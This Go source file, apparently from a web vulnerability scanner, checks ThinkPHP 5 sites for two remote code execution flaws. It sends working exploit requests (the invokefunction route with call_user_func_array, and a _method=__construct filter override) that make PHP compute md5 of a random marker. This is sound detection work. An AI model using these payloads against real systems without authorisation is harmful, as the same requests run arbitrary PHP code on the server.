package apps

import (
	"context"
	"crypto/md5" //nolint:gosec // the probe asks PHP for an MD5, as a proof, not for security
	"crypto/rand"
	"encoding/hex"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(ThinkPHP{}) }

const (
	ruleThinkPHPInvoke = "app.thinkphp.cve-2018-20062"
	ruleThinkPHPMethod = "app.thinkphp.method-override-rce"
)

// ThinkPHP checks ThinkPHP 5 for its two remote code execution flaws, each
// shown by PHP computing md5() of a random marker into the page (the hash
// is in no request):
//
//   - the invokefunction route (CVE-2018-20062; 5.0 before 5.0.23, 5.1
//     before 5.1.31): s=index/\think\app/invokefunction calls any PHP
//     function, with the arguments given, as the router doesn't check
//     controller names;
//   - the _method override (5.0.23 and earlier): a POST with
//     _method=__construct rebuilds the request from the body, filters
//     included, and the captcha route runs them on server[REQUEST_METHOD]
//     (here md5, then printf to print it).
//
// It runs where the collected pages show PHP, at the site's root
// (index.php). md5 and printf change nothing. Validated on 5.0.20,
// 5.0.23, and 6.0.12 in test/labs/thinkphp.
type ThinkPHP struct{}

func (ThinkPHP) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.thinkphp",
		Name: "ThinkPHP 5 remote code execution (invokefunction, CVE-2018-20062; _method override)",
		Description: "On PHP sites, asks ThinkPHP's router to call md5() on a random marker, through the invokefunction " +
			"route and through the _method override: the hash in the page means any PHP function runs. md5 and printf " +
			"change nothing.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Shows(stack.Language, "php")},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "thinkphp", "php", "rce"},
		Rules:         []string{ruleThinkPHPInvoke, ruleThinkPHPMethod},
	}
}

func thinkMarker() (string, string) {
	b := make([]byte, 6)
	_, _ = rand.Read(b)
	m := "yawast" + hex.EncodeToString(b)
	sum := md5.Sum([]byte(m)) //nolint:gosec // see the import
	return m, hex.EncodeToString(sum[:])
}

func (ThinkPHP) Run(ctx context.Context, env *engine.Env) error {
	index := env.Target.ResolveReference(&url.URL{Path: "/index.php"})

	// The invokefunction route.
	m, want := thinkMarker()
	invoke := *index
	invoke.RawQuery = `s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=md5&vars[1][]=` + m
	if ex, err := env.HTTP.Get(ctx, invoke.String()); err == nil && strings.Contains(string(ex.Body), want) {
		emitThinkPHP(env, ruleThinkPHPInvoke, ex, invoke.String(), http.MethodGet, "s", "query", invoke.RawQuery, want, m)
	}

	// The _method override, through the captcha route.
	m, want = thinkMarker()
	captcha := *index
	captcha.RawQuery = "s=captcha"
	body := "_method=__construct&filter[]=md5&filter[]=printf&method=get&server[REQUEST_METHOD]=" + m
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, captcha.String(), strings.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	if ex, err := env.HTTP.Do(req); err == nil && strings.Contains(string(ex.Body), want) {
		emitThinkPHP(env, ruleThinkPHPMethod, ex, captcha.String(), http.MethodPost, "_method", "body", body, want, m)
	}
	return nil
}

func emitThinkPHP(env *engine.Env, rule string, ex *httpx.Exchange, u, method, param, in, payload, want, marker string) {
	ev := ex.Evidence()
	ev.Payload = payload
	ev.Highlight = want
	ev.Data = map[string]string{"marker": marker, "md5": want,
		"shown": "the page carried md5(" + marker + "), which the request had PHP compute"}
	env.Emit(finding.Finding{RuleID: rule, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u, Method: method, Parameter: param, ParameterIn: in}, Evidence: ev})
}
